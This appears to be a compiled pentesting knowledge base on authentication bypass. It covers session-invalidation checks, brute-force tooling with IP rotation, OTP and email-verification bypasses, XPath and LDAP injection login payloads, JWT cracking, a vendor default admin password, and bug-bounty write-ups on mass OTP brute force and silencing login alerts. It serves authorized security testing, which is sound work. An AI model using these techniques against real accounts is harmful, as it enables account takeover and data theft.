Engagement selfhosted-recharge, observed 2026-10-22 on own store t7xupe-q1 (store_id 228583). Once the Recharge 'Payment Methods' app block is published on the customer-account (SCAS) Profile page, the customer's account page runs a Recharge UI extension which: (1) POST https://admin.rechargeapps.com/shopify_session_token_access?shop_url=<store>.myshopify.com body {'token': <Shopify SCAS session JWT>} — session JWT: HS256, iss=https://<store>.myshopify.com/checkouts, dest=<store>, aud=<recharge client_id 0009de8c024a6126315f5dcd4250fd61>, sub=gid://shopify/Customer/<shopify_customer_id>, jti, 5min ttl, no auth header. (2) Response {api_token: <RS256 JWT>} — claims: ver 1.0.0, store_id, api_token_id (incrementing per mint), storefront_access_token_id: null, iat/exp 3600s, scopes [customer_portal_access, read_credit_accounts, read_credit_summary, read_customers, read_discounts, read_gift_products, read_gift_purchases, read_membership_programs, read_memberships, read_orders, read_payment_methods, read_product_search, read_products, read_plans, read_store, read_subscriptions, read_tiered_discounts, write_bundle_id, write_credit_redemptions, write_customers, write_memberships, …

---

## Session invalidation fixation and cookie shape battery impor

HackTricks holds only scattered invalidation bullets; this is the full operational ladder. Needs two live browser surfaces (a second browser profile with an armed session tab, or two distinct cookies driven via a repeater). INVALIDATION CHECKS (two-surface procedure) - Change password in surface 1 -> surface 2's session still valid? (not invalidated = finding). - Password change completed via the RESET flow -> do all pre-reset sessions die? (same check). - Enable 2FA in surface 1 -> surface 2 still valid? (pairs with the 2FA battery enable-plane item). - Logout from one tab -> second tab: update profile data and save: still accepted? Repeater replay of any account-change request AFTER logout: still succeeds? (logout invalidation gap). - Alt+Left / back-arrow shows profile data after logout => cached DISPLAY vs live session: confirm with one live server action before calling it a session bug (client-side artifact trap). - Kicked/removed from workspace or team -> previously visible comments/files/resources still readable (invalidation gap; also logged under access-control).

---

## Session invalidation fixation and cookie shape battery impor

… t a session bug (client-side artifact trap). - Kicked/removed from workspace or team -> previously visible comments/files/resources still readable (invalidation gap; also logged under access-control). FIXATION / REUSE - Copy cookies into a second browser context -> logout in the original -> old cookie STILL authenticates = session fixation / no invalidation on logout. - Stronger form: after logging back in with the original account, the stolen old cookie REMAINS valid. - Pre-2FA-phase cookies captured and later accepted (see 2FA battery session ladder). COOKIE SHAPE / ROTATION - base64-reversible session blobs: decode -> tamper -> re-encode and retry. - No new/rotated cookie issued on login, logout or timeout; multiple concurrent sessions sharing one stable value; never-ending cookie lifetime; failure to invalidate old cookies across the board.

---

## Bruteforce

In a web context, brute-forcing refers to the method of attempting to gain unauthorized access to web applications, particularly through login forms or other user input fields. Attackers systematically input numerous combinations of credentials or other values (e.g., iterating through numeric ranges) to exploit weak passwords or inadequate security measures. For instance, they might submit thousands of username and password combinations or guess security tokens by iterating through a range, such as 0 to 10,000. This method can lead to unauthorized access and data breaches if not mitigated effectively. Countermeasures like rate limiting, account lockout policies, CAPTCHA, and strong password requirements are essential to protect web applications from such brute-force attacks.

> Source: PayloadAllTheThings

---

## Burp Suite Intruder

* **Sniper attack**: target a single position (one variable) while cycling through one payload set.

```ps1
Username: password Username1:Password1 Username1:Password2 Username1:Password3 Username1:Password4
```

* **Battering ram attack**: send the same payload to all marked positions at once by using a single payload set.

```ps1
Username1:Username1 Username2:Username2 Username3:Username3 Username4:Username4
```

* **Pitchfork attack**: use different payload lists in parallel, combining the nth entry from each list into one request.

```ps1
Username1:Password1 Username2:Password2 Username3:Password3 Username4:Password4
```

* **Cluster bomb attack**: iterate through all combinations of multiple payload sets.

```ps1
Username1:Password1 Username1:Password2 Username1:Password3 Username1::Password4 Username2:Password1 Username2:Password2 Username2:Password3 Username2:Password4
```

> Source: PayloadAllTheThings

---

## FFUF

```bash
ffuf -w usernames.txt:USER -w passwords.txt:PASS \ -u https://target.tld/login \ -X POST -d "username=USER&password=PASS" \ -H "Content-Type: application/x-www-form-urlencoded" \ -H "X-Forwarded-For: FUZZ" -w ipv4-list.txt:FUZZ \ -mc all
```

> Source: PayloadAllTheThings

---

## HTTP Pipelining

HTTP pipelining is a feature of HTTP/1.1 that lets a client send multiple HTTP requests on a single persistent TCP connection without waiting for the corresponding responses first. The client "pipes" requests one after another over the same connection.

> Source: PayloadAllTheThings

---

## Network IPv4

Use multiple proxies to simulate multiple clients.

```bash
proxychains ffuf -w wordlist.txt -u https://target.tld/FUZZ
```

* Use `random_chain` to rotate each request

```ps1
random_chain
```

* Set the number of proxies to chain per connection to 1.

```ps1
chain_len = 1
```

* Finally, specify the proxies in a configuration file:

```ps1
# type host port socks5 127.0.0.1 1080 socks5 192.168.1.50 1080 http proxy1.example.com 8080 http proxy2.example.com 8080
```

> Source: PayloadAllTheThings

---

## Network IPv6

Many cloud providers, such as Vultr, offer /64 IPv6 ranges, which provide a vast number of addresses (18 446 744 073 709 551 616). This allows for extensive IP rotation during brute-force attacks.

> Source: PayloadAllTheThings

---

## TLS Stack - JA3

JA3 is a method for fingerprinting TLS clients (and JA3S for TLS servers) by hashing the contents of the TLS "hello" messages. It gives a compact identifier you can use to detect, classify, and track clients on the network even when higher-level protocol fields (like HTTP user-agent) are hidden or faked. > JA3 gathers the decimal values of the bytes for the following fields in the Client Hello packet; SSL Version, Accepted Ciphers, List of Extensions, Elliptic Curves, and Elliptic Curve Formats. It then concatenates those values together in order, using a "," to delimit each field and a "-" to delimit each value in each field. * Burp Suite JA3: `53d67b2a806147a7d1d5df74b54dd049`, `62f6a6727fda5a1104d5b147cd82e520` * Tor Client JA3: `e7d705a3286e19ea42f587b344ee6865` **Countermeasures:** * Use browser-driven automation (Puppeteer / Playwright) * Spoof TLS handshakes with [lwthiker/curl-impersonate](https://github.com/lwthiker/curl-impersonate) * JA3 randomization plugins for browsers/libraries

> Source: PayloadAllTheThings

---

## authentication: Test password quality rules

Test password quality rules

---

## authentication: Test for username enumeration

Test for username enumeration

---

## authentication: Test resilience to password guessing

Test resilience to password guessing

---

## authentication: Test account recovery function

Test account recovery function

---

## authentication: Test remember me function

Test remember me function

---

## authentication: Test impersonation function

Test impersonation function

---

## authentication: Test username uniqueness

Test username uniqueness

---

## authentication: Check unsafe distribution of credentials

Check unsafe distribution of credentials

---

## authentication: Test for fail-open conditions

Test for fail-open conditions

---

## authentication: Test multi-stage mechanisms

Test multi-stage mechanisms

---

## Authentication and email-verification bypass battery

OTP / LOGIN SHAPED FLOWS - Attacker account: submit OTP, COPY the request body, DROP the request; then create the account under victim email/phone reusing the attacker request body (state carryover). - Login-OTP response additions: add "type":3 to the response body; change "type":"login" to "register". Client-side artifacts need server continuation trust. - Cross-account OTP swap: two accounts request OTP; switch the codes both directions; check acceptance. - Trusted-device skip: body {"deviceAuth[remember]":true,"deviceAuth[answer]":"test"} -> DELETE the deviceAuth[answer] key so the saved-device path skips the secret question entirely. - Page harvesting: login vs registration vs password-reset page response diffs (user/pass discrepancy flaws); no account lockout; weak password policy (space-only password accepted); password not required for sensitive account updates. EMAIL-VERIFICATION CIRCULAR FAMILY (the core shapes) - A->B->A: account with victim@email -> change email to attacker -> click the verify link -> change email BACK to victim => shows verified with zero victim involvement. - No-click variant: victim@email, do NOT …

---

## OTP and 2FA bypass battery - delta + operational ladder

NOTE: HackTricks 2fa-bypass.md already covers the generic battery (brute, response manipulation, code reuse, no rate limit, direct next endpoint, forged Referer, OAuth path, session tricks). This note is the DELTA plus the operational ladder; validate everything live. Client-side-only tricks flagged - they are real bugs only when the SERVER trusts the client-modified state on a continuation request (see methodology trap note). REQUEST/RESPONSE TAMPERING - Remove 2FA/OTP parameter entirely, or remove code+param together; null/empty/000000 entry; boolean flips (otp_required:false, otpRequired false, remember flags); email-as-array in JSON. - OTP array membership bypass: send code as JSON array {"code":["1234","1111","REALCODE","2222",...]} or {"otp":[...]} - real where the backend flattens/membership-tests arrays instead of taking the single value. - /code-removal pattern (exam.me write-up): intercept the OTP-verify API request, delete the /code segment of the URL path, append password and password_confirmation fields in the body => new password set WITHOUT the OTP. - Response editing (CLIENT-SIDE ARTIFACT): 400->200, redirect …

---

## Authentication Bypass — Various Techniques — Otp bypass

- techniques: ["Enter old/expired OTP", "Brute force (no rate limit)", "Null or empty entry: 000000 or empty string", "Response manipulation — change error response to success", "Status code manipulation — change 400 to 200", "JSON array OTP: send multiple codes in array", "Use OTP from account A in account B", "Use unused verification link to bypass 2FA", "Leak OTP via Burp — check response body"]

---

## **Bypass regular login**

See [Proxmox VE](../../network-services-pentesting/pentesting-web/proxmox-ve.md#root-cause-chain) for a product-specific example of authentication state confusion.

If you find a login page, test the following authentication and authorization failure modes.

- Check for **comments** inside the page (scroll down and to the right?)
- Check if you can **directly access the restricted pages**
- Check to **not send the parameters** (do not send any or only 1)
- Check the **PHP comparisons error:** `user[]=a&pwd=b` , `user=a&pwd[]=b` , `user[]=a&pwd[]=b`
- **Change the content type to JSON** and send JSON values, including Boolean values.
  - If you get a response saying that POST is not supported you can try to send the **JSON in the body but with a GET request** with `Content-Type: application/json`
- Check for a Node.js object-parsing issue with payloads such as `password[password]=1`.
  - In a vulnerable `mysqljs/mysql` construction, the object can produce a condition similar to: `SELECT id, username, LEFT(password, 8) AS snipped_password, email FROM accounts WHERE username = 'admin' AND password = password = 1;`. The chained comparison may evaluate as true.
  - If you can send a JSON object you can send `"password":{"password": 1}` to bypass the login.
  - Remember that to bypass this login you still need to **know and send a valid username**.
  - Adding the `"stringifyObjects": true` option when calling `mysql.createConnection` prevents this specific object-to-SQL behavior, but parameterized queries and strict schema validation should still be used.
- Check credentials:
  - [**Default credentials**](../../generic-hacking/brute-force.md#default-credentials) of the technology/platform used
  - **Common combinations** (root, admin, password, name of the tech, default user with one of these passwords).
  - Create a dictionary using **Cewl**, **add** the **default** username and password (if there is) and try to brute-force it using all the words as **usernames and password**
  - **Brute-force** using a bigger **dictionary (**[**Brute force**](../../generic-hacking/brute-force.md#http-post-form)**)**

---

## **Bypass regular login** — SQL Injection authentication bypass

[Here you can find several tricks to bypass the login via **SQL injections**](../sql-injection/index.html#authentication-bypass).

In the following page you can find a **custom list to try to bypass login** via SQL Injections:

---

## **Bypass regular login** — No SQL Injection authentication bypass

[Here you can find several tricks to bypass the login via **No SQL Injections**](../nosql-injection.md#basic-authentication-bypass)**.**

As the NoSQL Injections requires to change the parameters value, you will need to test them manually.

---

## **Bypass regular login** — XPath Injection authentication bypass

[Here you can find several tricks to bypass the login via **XPath Injection.**](../xpath-injection.md#authentication-bypass)

```
' or '1'='1
' or ''='
' or 1]%00
' or /* or '
' or "a" or '
' or 1 or '
' or true() or '
'or string-length(name(.))<10 or'
'or contains(name,'adm') or'
'or contains(.,'adm') or'
'or position()=2 or'
admin' or '
admin' or '1'='2
```

---

## **Bypass regular login** — LDAP Injection authentication bypass

[Here you can find several tricks to bypass the login via **LDAP Injection.**](../ldap-injection.md#login-bypass)

```
*
*)(&
*)(|(&
pwd)
*)(|(*
*))%00
admin)(&)
pwd
admin)(!(&(|
pwd))
admin))(|(|
```

---

## **Bypass regular login** — Remember Me

If the page has "**Remember Me**" functionality check how is it implemented and see if you can abuse it to **takeover other accounts**.

---

## **Bypass regular login** — Redirects

Pages usually redirect users after login. Check whether the destination can be altered to cause an [**Open Redirect**](../open-redirect.md), especially when authorization codes or other secrets could be sent through the redirect flow.

#### ASP.NET execution after redirect (EAR)

Do not assume that a `30x` response means the protected ASP.NET page stopped processing. In **execution after redirect** (CWE-698), the application recognizes an unauthenticated request and sets a redirect, but protected rendering or actions still run in the original response.

The high-risk ASP.NET pattern is `Response.Redirect(url, false)` followed by `HttpApplication.CompleteRequest()`. The `false` `endResponse` argument explicitly avoids terminating the current page, while `CompleteRequest()` advances the ASP.NET HTTP pipeline toward `EndRequest`; it does **not** abort the current call stack or guarantee that later page-lifecycle callbacks and rendering cannot run. A `return` after the helper only exits that method.

```csharp
if (!IsAuthenticated())
{
    Response.Redirect("/login.aspx", false);
    Context.ApplicationInstance.CompleteRequest();
    return;
}
```

Test the raw response with redirect following disabled. Compare status, `Location`, body length, and body markers against a normal redirect; inspect whether protected HTML, hidden ASP.NET form fields, secrets, or action results appear after an `Object moved` page. If authorized for active validation, replay the exposed form/action directly rather than merely rendering untrusted response HTML.

```bash
curl -kisS --max-redirs 0 https://target.example/protected.aspx \
  -o /tmp/response.txt
grep -Ei 'HTTP/|Location:|Content-Length:|__VIEWSTATE|Object moved' /tmp/response.txt
```

For source or decompiled-code review, search for `Redirect(..., false)`, wrappers combining `Redirect` with `CompleteRequest`, and authentication checks inside `Page_Load`, `Page_Init`, or event handlers. Trace the **whole page lifecycle** and independently authorize every state-changing handler; a redirect is navigation, not an authorization boundary.

A useful exploitation chain is **EAR → configuration access → unsafe upload destination**. A path check that only creates and deletes a test file proves writability, not that the destination is an approved share or non-executable directory. If configuration accepts an IIS webroot, also test secondary ingestion paths: an ordinary upload may randomize names and remove extensions while automatic archive extraction restores attacker-controlled entry names such as `shell.aspx`. See [Zip/Tar File Automatically decompressed Upload](../file-upload/README.md#ziptar-file-automatically-decompressed-upload), [Archive Extraction Path Traversal](../../generic-hacking/archive-extraction-path-traversal.md), and [IIS writable-webroot execution](../../network-services-pentesting/pentesting-web/iis-internet-information-services.md#writable-webroot--aspx-command-shell).

For a non-destructive Progress ShareFile check, watchTowr's detector requests `/ConfigService/Admin.aspx` without following the redirect and flags the vulnerable behavior when it receives `302` plus a response body larger than 10,000 characters; it deliberately does not exercise the upload/RCE stage.

---

## **Bypass regular login** — Client-side authentication & authorization bypass in SPAs

Some applications only protect routes/actions in the **frontend** (route guards, hidden buttons, `localStorage` / `sessionStorage`, feature flags, or JSON fields such as `role`, `groups`, `is_active`, `PluginId`, `TimeoutStatus`). If the **backend APIs don't re-check authentication and authorization**, you can often unlock the whole UI or perform the action directly.

Quick workflow:

1. **Read the JS bundle** (`main.js`, chunks, source maps) and search for `authRequired`, `beforeEach`, `isUserLoggedIn`, `localStorage`, `sessionStorage`, `userInfo`, `token`, `exp`, `role`, `groups`, `is_active`, `PluginId`, `TimeoutStatus`.
2. **Locate the trust boundary**: identify whether the SPA only checks that a storage key exists, a date is in the future, or a JSON field is truthy.
3. **Forge the expected state** in DevTools or intercept proxy traffic to modify the relevant response fields.
4. **Validate impact server-side** by performing the hidden action or calling the API directly. If the server accepts it, this is a real auth/authz bypass, not just a cosmetic UI issue.

Common patterns:

- **Storage-only login check**: if `isUserLoggedIn()` only checks `localStorage.getItem("token")` and whether `tokenExpiry` is in the future, set both values manually and reload.
- **JWT-like parsing without verification**: if frontend code only splits `token` on `.`, base64url-decodes the payload, and reads claims like `_id` or `exp`, any syntactically valid JWT-like value with the expected claims may satisfy the SPA unless the backend verifies it.
- **Truthy-object resolver**: if a route resolver only checks `if (userInfo)`, `sessionStorage.setItem("userInfo", JSON.stringify({}))` is often enough because `{}` is valid JSON and truthy.
- **Response-driven authorization**: intercept endpoints such as `GetSessionInfo` / `GetNotifications` and replace `null` / `false` values in fields like `Groups`, `PluginId`, or `UserCanUpdate*`; also try removing logout indicators such as `"TimeoutStatus":"Timeout"`.
- **UI-only privilege flags**: flip booleans such as `is_active`, `canEdit`, `isAdmin`, or feature flags in profile/account responses to reveal hidden functionality, then try the newly exposed write action.

---

## Other Checks

- Check if you can **enumerate usernames** abusing the login functionality.
- Check the intended autocomplete policy for password and sensitive inputs. The valid value for disabling ordinary form autocomplete is `autocomplete="off"`, not `false`, although browsers and password managers may still offer credential storage. Use purpose-specific tokens such as `current-password`, `new-password`, and `one-time-code` where appropriate.

---

## Tools

- [ticarpi/jwt_tool](https://github.com/ticarpi/jwt_tool) -  🐍 A toolkit for testing, tweaking and cracking JSON Web Tokens
- [brendan-rius/c-jwt-cracker](https://github.com/brendan-rius/c-jwt-cracker) - JWT brute force cracker written in C
- [PortSwigger/JOSEPH](https://portswigger.net/bappstore/82d6c60490b540369d6d5d01822bdf61) - JavaScript Object Signing and Encryption Pentesting Helper
- [jwt.io](https://jwt.io/) - Encoder/Decoder

---

## JWT Format

JSON Web Token : `Base64(Header).Base64(Data).Base64(Signature)`

Example : `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFtYXppbmcgSGF4eDByIiwiZXhwIjoiMTQ2NjI3MDcyMiIsImFkbWluIjp0cnVlfQ.UL9Pz5HbaMdZCV9cS9OcpccjrlkcmLovL2A2aiKiAOY`

Where we can split it into 3 components separated by a dot.

```powershell
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9        # header
eyJzdWIiOiIxMjM0[...]kbWluIjp0cnVlfQ        # payload
UL9Pz5HbaMdZCV9cS9OcpccjrlkcmLovL2A2aiKiAOY # signature
```

---

## SMTP MAIL FROM spoofing: connect straight to the MX and send as the domain

Microsoft's Outlook mail servers accepted a direct SMTP connection from the internet, and with no authentication the sequence `EHLO x` / `MAIL FROM:<secure@microsoft.com>` / `RCPT TO:<me@outlook.com>` / `DATA` returned 250 at every step and delivered the mail to an Outlook user with a spoofed Microsoft sender (it only worked Outlook-to-Outlook). MSRC treated it as a vulnerability and fixed it. Test the MX of any in-scope domain: resolve MX, connect with `openssl s_client -starttls smtp -connect mx:25` or `telnet mx 25`, then try `MAIL FROM` with an internal address and `RCPT TO` your own test identity; a 250 followed by delivery is sender spoofing. Only send to addresses you control.

> Source: https://medium.com/@abbasheybati1/send-email-from-anyone-to-any-user-outlook-microsoft-69fce333066d

---

## A tag parameter decided the post-login step - set it to 2 and skip the admin password

A government electoral site redirected users to an admin panel on `:8080/utility/Frame.php`. The login page source contained a hidden `tag` parameter that selected the action executed after authentication; sending `tag=2` took the form straight into the administrative database panel with no credentials at all (and the panel allowed PHP upload -> RCE). Read the HTML/JS of every login page for hidden parameters that steer the post-auth flow (`tag`, `action`, `step`, `type`, `mode`), and try every small value (0,1,2,3) before assuming the credential check is the only gate.

> Source: https://cyberchiranjit.medium.com/unveiling-a-critical-vulnerability-in-the-assam-electoral-website-acd4411f45c8

---

## The verification token was displayed in the app before you could ever read the mailbox

Sign-up at the target gave 48 hours of limited access, then demanded email verification. Registering with `admin@redacted.com` - an address with no mailbox access - still displayed the verification link/token in the "verify your email" tab's URL, and the same token value appeared in the email template: `GET /Login/UserEmailConfirm?Token=<token>` completed the verification. Anyone could therefore claim any address, including an admin's, and the platform treated it as verified (the team accepted it as email-verification bypass / pre-auth account takeover). When a registration flow tells you to check your inbox, look for the token or link in the response body, hidden fields, page source and any "resend" response before trying to control the mailbox.

> Source: https://infosecwriteups.com/bypassing-email-verification-of-high-profile-tech-company-e592cc4a89ce

---

## The verification code leaked into the response body on the second wrong attempt

A company-only registration panel mailed a verification code to the employee address. The JS bundle contained a real company address (`@examplecompanyx.com`), so the domain check passed. Guessing the code failed, but submitting a wrong code twice made the app return the actual verification code inside the response body on the second attempt - pasting it produced an employee session. On every code-entry step, submit a wrong code twice and diff the response (body, page source, headers) for the expected value, and mine the JS bundle for internal email domains that satisfy allowlist checks. Once inside, check employee-list endpoints for full-record JSON and any `/sms` panel - both were present here.

> Source: https://mehmetserifpasa.medium.com/bir-enerji-%C5%9Firketinin-%C3%A7al%C4%B1%C5%9Fan-paneline-eri%C5%9Fme-ser%C3%BCvenim-bugbountytips-ccb08443ace9

---

## Intershop ships with a documented default administrator password

The store was Intershop: the JS bundle and `robots.txt` gave the platform away (`INTERSHOP`), and the vendor's own documentation describes the default management login - `admin` / `!InterShop00!` with organization `Operations`, at `/INTERSHOP/web/WFS/SLDSystem`. That combination opened the administration panel of a live store and earned a P1. The pattern is worth memorising for e-commerce recon: identify the platform from the assets, then look up its default credentials and admin path in the vendor documentation - Intershop, Shopware, Magento, PrestaShop, Bagisto and friends all have documented defaults that ship enabled more often than anyone would like.

> Source: https://systemweakness.com/default-credentials-p1-with-reward-in-a-bug-bounty-program-1aad9c008619

---

## Setting the reset token to null turned the reset endpoint into a 0-click takeover

The password-reset flow sends the client a `reset_password_token` when the reset is initiated, and the final step submits that token with the new password. Change the token to `null` and substitute the victim's e-mail in the same request: the server treats "no token" as "no token required" and starts a reset for that address, so the attacker receives the reset mail and completes the takeover with no interaction from the victim. The general test for every reset flow: remove the token, empty it, set it to null, set it to zero, and set it to another account's token - each of those is a different server-side decision, and only one of them should be refused.

> Source: https://medium.com/@elcapitano7x/behind-the-screen-the-forgotten-password-feature-that-almost-failed-us-a3e67e103cc5

---

## A four-character signup code with no rate limit made every account verifiable

The sign-up form sent a verification code of four characters from A-Z and 0-9 - about a million combinations - and the endpoint that checked it had no throttle and no lockout: a hundred wrong codes came back 404, the right one came back 201 and the account was created. Because the code was never really checked in practice, any address could be "verified" - including government, educational and military mailboxes, which the programme wanted reserved for real staff. The lesson: the length of a verification code sets the cost of guessing it, so a four-character code needs a hard rate limit, an attempt counter and an expiry; and the set of e-mail domains you allow is a policy that has to be enforced by code, not by the fact that verification usually works.

> Source: https://medium.com/@boogsta/signing-up-with-government-and-military-emails-4ebed8da5135

---

## COMB breach-dataset lookups as a PII/info-disclosure lane

Use the public COMB (Combination Of Many Breaches, 3.2B credentials) search UI at proxynova.com to check emails on the target's domains for leaked username/password pairs. Credentials found in breach data frequently still work on the target's login (password reuse), yielding authenticated access and PII exposure - reported as easy P1s by the author. Always verify scope allows credential testing against the program's own accounts, use test inboxes where possible, and never test credentials belonging to other real users beyond a minimal proof.

> Source: https://medium.com/@Ajakcybersecurity/find-pii-info-disclosure-bugs-with-this-simple-gui-tool-easy-p1-7507a34ae172

---

## eXtplorer admin login - removing the password field from the request

eXtplorer (open-source web file manager) admin-panel bypass: find instances via Shodan (title:"explorer"), open the login, send admin/admin through Burp to capture the request where the credentials appear in plain text, then REMOVE the password field from the request entirely and forward it - the login succeeds as admin on vulnerable versions (the server-side check treats a missing password field differently from a wrong one: absent keys skip the comparison). Generic lesson: on any login form, after testing wrong credentials, also replay the request with the password (and then the username) parameter REMOVED - isset/empty confusions in auth handlers make absent fields pass checks that wrong values fail. eXtplorer instances are file managers, so admin access means file upload/download/edit on the web server - RCE-grade impact.

> Source: https://medium.com/@paraskhorwal9/the-easiest-admin-panel-bypass-4b6fb4d7d1ea

---

## Old password never expires after password changes - multiple credentials stay live

After ANY password change, immediately try authenticating with the OLD password - Cloudflare's dashboard (2023, triaged+resolved, CWE-620) kept every previously-set password valid indefinitely: change pw1->pw2, then change again using the ORIGINAL pw1 as the old-password value (pw1->pw3), and pw1 still logs in. Multiple simultaneously-active credentials defeat credential rotation entirely - an attacker who once knew the password keeps persistent access through any recovery password change. Pairs with the session-invalidation check (old session after password change); test both, they fail independently.

> Source: https://medium.com/@iambuvanesh/cloudflare-bug-bounty-first-old-password-does-not-expire-after-password-change-b767a050d231

---

## Diff the reset token across TWO accounts - an account-independent (constant) hash makes every reset link forgeable with just the victim's email

Beyond the covered same-account reissue checks (token not invalidated on reissue, link replayable after use), run the CROSS-ACCOUNT diff on password-reset tokens: request a reset for your attacker account, extract the token from the emailed link, then request a reset for a second (victim-shaped) account and compare the token values. In this instance the hash parameter (e.g. hash=FoFTtvpdhqRtg in .../index.php?content=loginresetpasswd&...&email=<account>&hash=<token>) was IDENTICAL for both accounts - the token carries no account binding, so the value from your own reset email is the value that authenticates the victim's reset. Chain mechanics observed: (1) swapping just the email parameter in an old link FAILED - the server required an outstanding reset row for that address; (2) so trigger forgot-password FOR the victim first (this emails them a link but needs no victim action), then build/complete the victim's reset URL using the universal hash from your own email; (3) set a new password and log in - zero victim interaction. Distinct from the covered email-derived tokens (sha1(email), per-account deterministic): here the token is per-NOTHING - same value across users and reissues. Detection battery: reset for A, reset for B, compare; if equal, the token is a global constant (or derived from a non-account input like a time bucket) and the reset flow reduces to knowing the victim's email. (Thin piece, no disclosure outcome stated - kept for the uncovered cross-account-identity check.)

> Source: https://medium.com/@mahmodziad40/zero-click-ato-via-reusable-password-reset-token-3299d0bfc005

---

## Suppress new-session security notifications with an unrecognized User-Agent - the alert logic is gated on browser recognition

When a platform sends security notifications for new sessions/logins (message includes time + browser name taken from the session's User-Agent), test whether the NOTIFICATION ITSELF is gated on browser recognition: send the authentication request with an unrecognized or blank User-Agent and observe whether the alert fires. In this financial application, the server compared the session UA against a list of known browsers - an unrecognized UA made it silently skip BOTH the in-app notification and the email alert, completely disabling the account's security-alert logic. Attack shape: an attacker with stolen credentials logs in with a custom UA string -> stealth login, victim never learns their account was accessed (critical on investment/finance platforms where these alerts are the detection layer). Generalization: for any notification/alert feature (new device, new login, password change, unusual location), identify the request field the notification content AND its trigger condition derive from (User-Agent, device name, IP, locale) and manipulate it - when the feature keys its 'should we notify' decision on parsing the same field it displays, breaking the parse breaks the alert. Detection tell that led here: the notification content visibly mirrored the request's User-Agent, which makes the UA both an injection vector and a suppression switch.

> Source: https://medium.com/@luq0x/how-a-logic-flaw-allowed-silent-logins-in-a-financial-application-5eed48939018

---

## When password validation runs BEFORE the rate limiter, the rate-limit response itself becomes a password oracle

On endpoints that confirm the current password before a sensitive change (change-email, change-password, account deletion), watch the ORDER of validation vs rate limiting: in this instance the change-email API returned {"error":"Bad credentials"} for wrong passwords, but after ~10k attempts the CORRECT password produced a DIFFERENT response - {"error":"You have been rate limited..."} - because password validation happened first and only then tripped the limiter. The rate-limit message therefore leaks that the password was right: a password oracle reachable with any stolen/active session. Attack value: confirm a user's password without a login attempt (survives session expiry, enables cross-service credential stuffing, confirms creds for phishing credibility, and lets a session-holder take over the account by changing its email). Battery: (1) send a known-WRONG password repeatedly and note the error string; (2) send the KNOWN-CORRECT password (own account) past the rate-limit threshold; (3) if the two responses differ - especially when the limiter's message appears only on the correct password - the validate-then-limit ordering is the bug; (4) report the ordering (validation must come after limiting, or errors must be uniform), not just 'weak rate limiting'. Distinct from classic login error differentials: here BOTH responses are error messages and the oracle signal is which ERROR you get.

> Source: https://medium.com/@ch1ta/weak-rate-limiting-password-oracle-in-change-email-endpoint-got-me-bounty-reward-15de040a656f

---

## Swap the Content-Type AWAY from JSON to skip a validation layer that is bound to the JSON parser

POST /update-email required email + password + captcha when sent with Content-Type: application/json. Removing the captcha or password field, or changing the HTTP method, all failed. Changing the Content-Type to text/html or application/xml was ACCEPTED - the email changed without the password. Mechanism: the required-field validation only ran on the JSON parsing path; with a non-JSON content type the validator found nothing to validate and silently passed, while the handler still processed the update. Battery: (1) on any endpoint enforcing password/captcha/2FA confirmation, replay the SAME body under every content type - application/xml, text/html, text/plain, x-www-form-urlencoded, multipart/form-data - and diff which validations fire; (2) the failure mode to look for is a SILENT PASS (200, update processed), not an error - errors mean the layer held; (3) report framing: 'the password confirmation is a property of the JSON deserializer, not of the business logic'; remediation is server-side field validation independent of content type plus 415 for unsupported types. This is the inverse of the classic login-page direction (swapping TOWARD JSON for type juggling, see the kb login-bypass tip in this file): here you swap AWAY from the expected type to SKIP a validation layer.

> Source: https://medium.com/@karim.hikal1/bypass-password-confirmation-on-change-email-d0e69bf0e99c

---

## Mass-distributed OTP brute force - when per-account guessing fails, spread the budget across many accounts

Crumbl Cookies' phone login: RequestLoginCode (any name + phone) issues a 4-digit SMS code; ValidateLoginCode had no brute-force protection, the code space was only 10,000, and each code-request (requestId) tolerated ~25 wrong submissions plus 4-5 CONCURRENT login processes per phone number. Single-account brute force looked unprofitable, but requesting codes for MANY phone numbers and distributing the guess budget across them yielded ~25 account takeovers per 10,000 requests (60-90 seconds of Intruder): full name, address, last-4 of saved cards, order history, and gift-card purchases to self. Attack mechanics: Sniper the last 4 digits of smsPhoneNumber in RequestLoginCode, grep-extract each requestId from the responses, then Cluster Bomb ValidateLoginCode with requestId x smsCode; hits stand out by response length. The transferable economics: expected hits = (accounts x attempts-per-account) / keyspace - a 4-digit code with a 25-attempt allowance per requestId is a 0.25% per-account chance, but 400 parallel accounts make it a certainty. Battery: (1) measure the keyspace (4-digit = 10^4, 6-digit = 10^6) and the wrong-attempt allowance PER code request and PER phone; (2) check whether multiple concurrent code requests per phone are allowed (each mints a fresh allowance); (3) if the product (accounts x allowance) exceeds the keyspace, mass-distributed brute force is profitable - report as mass ATO, not a single-account rate-limit gap; (4) remediation levers to cite: longer codes, per-account AND global throttles, single active login process per phone. Distinct from the single-account OTP brute-force shapes (session rotation, attempt-counter races): the unit of attack is the COHORT, not the account.

> Source: https://medium.com/@collinpotter/how-the-cookie-crumbls-085614ecd0dd

---

## JWT Authentication Bypass — Overview

JWT vulnerabilities arise when the server fails to properly verify token signatures or trusts attacker-controlled header parameters. Common attacks: unverified signature, alg:none, weak HMAC secret, JWK/jku header injection, kid path traversal, RS256→HS256 algorithm confusion.

---

## JWT Authentication Bypass — Tools

- jwt_forgery.py (rsa_sign2n): python3 jwt_forgery.py <jwt1> <jwt2>
- hashcat: hashcat -a 0 -m 16500 <jwt> wordlist.txt
- python cryptography: pip install cryptography

---

## OAuth Implicit Flow — Authentication Bypass via Email Injection — Overview

In OAuth implicit flow, the access token is returned directly to the client in the URL fragment. The client app calls the provider's /me (userinfo) endpoint to get the user's profile, then POSTs the email+token to its own /authenticate endpoint. If the server trusts the email field in that POST without re-validating it against the token, an attacker can log in as any user by supplying an arbitrary email with a valid token.

---

## OAuth Implicit Flow — Authentication Bypass via Email Injection — Tools

- playwright
- burpsuite
- curl
- python3
